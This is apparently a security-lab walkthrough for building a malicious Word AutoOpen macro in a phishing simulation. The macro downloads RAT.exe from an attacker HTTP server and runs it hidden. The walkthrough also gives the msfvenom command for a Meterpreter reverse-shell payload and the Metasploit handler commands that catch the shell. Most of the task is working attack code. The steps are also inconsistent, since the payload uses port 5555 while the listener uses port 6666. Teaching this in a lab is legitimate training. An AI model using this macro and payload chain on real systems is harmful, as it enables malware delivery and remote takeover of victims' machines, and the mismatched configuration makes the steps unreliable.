## 🌟 Pre-requisites

1. Install Microsoft Word on your Windows 10 host using the provided installer as champuser:
https://tinyurl.com/2wfxfyb5
2. Extract the file and double-click on the ‘install’ script.
3. Wait for the install to finish. When it completes, it will have installed Microsoft Word.
4. Ensure Metasploit Framework is installed on your Kali/attack VM (msfconsole)
5. Have network connectivity between your attack VM and the Windows 10 target

<img width="400" height="120" alt="{7094AC7D-FE16-4033-902B-BD8D21623ED4}" src="https://github.com/user-attachments/assets/28d4f22f-c578-4c6e-beae-7a7e7ae50d5a" />

6. Perform all tasks as **champuser** unless otherwise specified







# Task 1: Macro Creation and Delivery

Objective: Create a malicious macro in Microsoft Word that downloads and executes a payload, demonstrating the technique threat actors use in phishing campaigns.

> Note: This task demonstrates how macro-based phishing attacks work. The macro you create will download one of the exes from your Metasploit handler and execute it. This is the same technique used by advanced persistent threat groups in targeted attacks.


<img width="621" height="238" alt="{AA859E62-06F3-40EF-918F-36ADF9167ED3}" src="https://github.com/user-attachments/assets/8f5d04f6-f508-4800-a9ed-6eea6ccbf856" />


### 1. Open Word and navigate to View > Macros > View Macros

### 2. Enter "AutoOpen" as the Macro Name and click Create

<img width="446" height="364" alt="{F906C46A-EEEF-45E1-A192-44F10AF795E9}" src="https://github.com/user-attachments/assets/3167dd8d-e9b5-4921-9ab4-eaf7a4d64a74" />


### 3. In the VBA editor, delete the default content and paste the provided macro code

```
Sub AutoOpen()
    Dim objShell As Object
    Dim objHTTP As Object
    Dim objStream As Object
    Dim strPath As String
    Dim strURL As String
    
    ' --- CONFIGURATION ---
    ' REPLACE THIS WITH YOUR ACTUAL IP ADDRESS AND RAT NAME
    strURL = "http://YOUR_ACTUAL_IP:PORT/RAT.exe"
    strPath = Environ("USERPROFILE") & "\Documents\launcher.exe"
    ' ---------------------

    ' 1. Validate URL
    If InStr(strURL, "YOUR_ACTUAL_IP") > 0 Then
        MsgBox "ERROR: You must replace YOUR_ACTUAL_IP with your real IP address.", vbCritical
        Exit Sub
    End If
    
    On Error GoTo ErrHandler
    
    ' 2. Download File
    Set objHTTP = CreateObject("MSXML2.XMLHTTP")
    objHTTP.Open "GET", strURL, False
    objHTTP.Send
    
    If objHTTP.Status <> 200 Then
        MsgBox "Download Failed. HTTP Status: " & objHTTP.Status, vbCritical
        Exit Sub
    End If
    
    ' 3. Save File
    Set objStream = CreateObject("ADODB.Stream")
    objStream.Type = 1 ' adTypeBinary
    objStream.Open
    objStream.Write objHTTP.ResponseBody
    objStream.Position = 0
    objStream.SaveToFile strPath, 2 ' adSaveCreateOverWrite
    objStream.Close
    
    ' 4. Verify File Exists
    If Dir(strPath) = "" Then
        MsgBox "CRITICAL: File was not saved to disk.", vbCritical
        Exit Sub
    End If
    
    ' 5. Run File
    Set objShell = CreateObject("WScript.Shell")
    ' Use cmd /c to ensure proper batch execution
    objShell.Run "cmd /c """ & strPath & """", 0, False
    
    Exit Sub

ErrHandler:
    MsgBox "ERROR " & Err.Number & ": " & Err.Description, vbCritical
End Sub
```

<img width="1002" height="585" alt="{B4E7EC6C-50AA-4F78-969F-FE5FF60E465B}" src="https://github.com/user-attachments/assets/0cbfe3fa-989f-4dad-bd4f-a1df1455a4e9" />


### 4. Replace the placeholder IP address (**YOUR_ACTUAL_IP**) with the IP address of your attack VM (10.0.17.47)

<img width="635" height="156" alt="image" src="https://github.com/user-attachments/assets/291e7e8f-376d-4772-b51f-e893dfe73418" />


### 5. Set up your Metasploit listener to receive the connection

* In one tab:

```
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<KALI_IP> LPORT=5555 -f exe > RAT.exe
```

<img width="788" height="125" alt="image" src="https://github.com/user-attachments/assets/8e81105f-34a5-4f78-b5ea-4f9534330937" />


```
cd Desktop
python3 -m http.server 8000
```
<img width="554" height="53" alt="image" src="https://github.com/user-attachments/assets/7c63eb47-8bed-4936-b1b9-b7928ca57a10" />

* In another tab run the following series of commands:

```
msfconsole -q
use exploit/multi/handler
set payload windows/x64/meterpreter/reverse_tcp
set LHOST 10.0.17.47
set LPORT 6666
exploit -j
```

### 6. Click the Play button in the VBA editor to execute the macro

<img width="551" height="142" alt="image" src="https://github.com/user-attachments/assets/95890d38-7fd0-4ccb-bf8e-f2de5a5b91c7" />


### 7. Verify that a shell session is established in Metasploit

<img width="1066" height="263" alt="image" src="https://github.com/user-attachments/assets/fc408ba2-45d4-4917-899a-fe26477dc6ee" />


### 8. Kill the Metasploit session and restart the listener for subsequent tasks

```
sessions -k 1
```

<img width="387" height="70" alt="image" src="https://github.com/user-attachments/assets/dcd7e956-c7f2-462e-90fe-62b59272a793" />






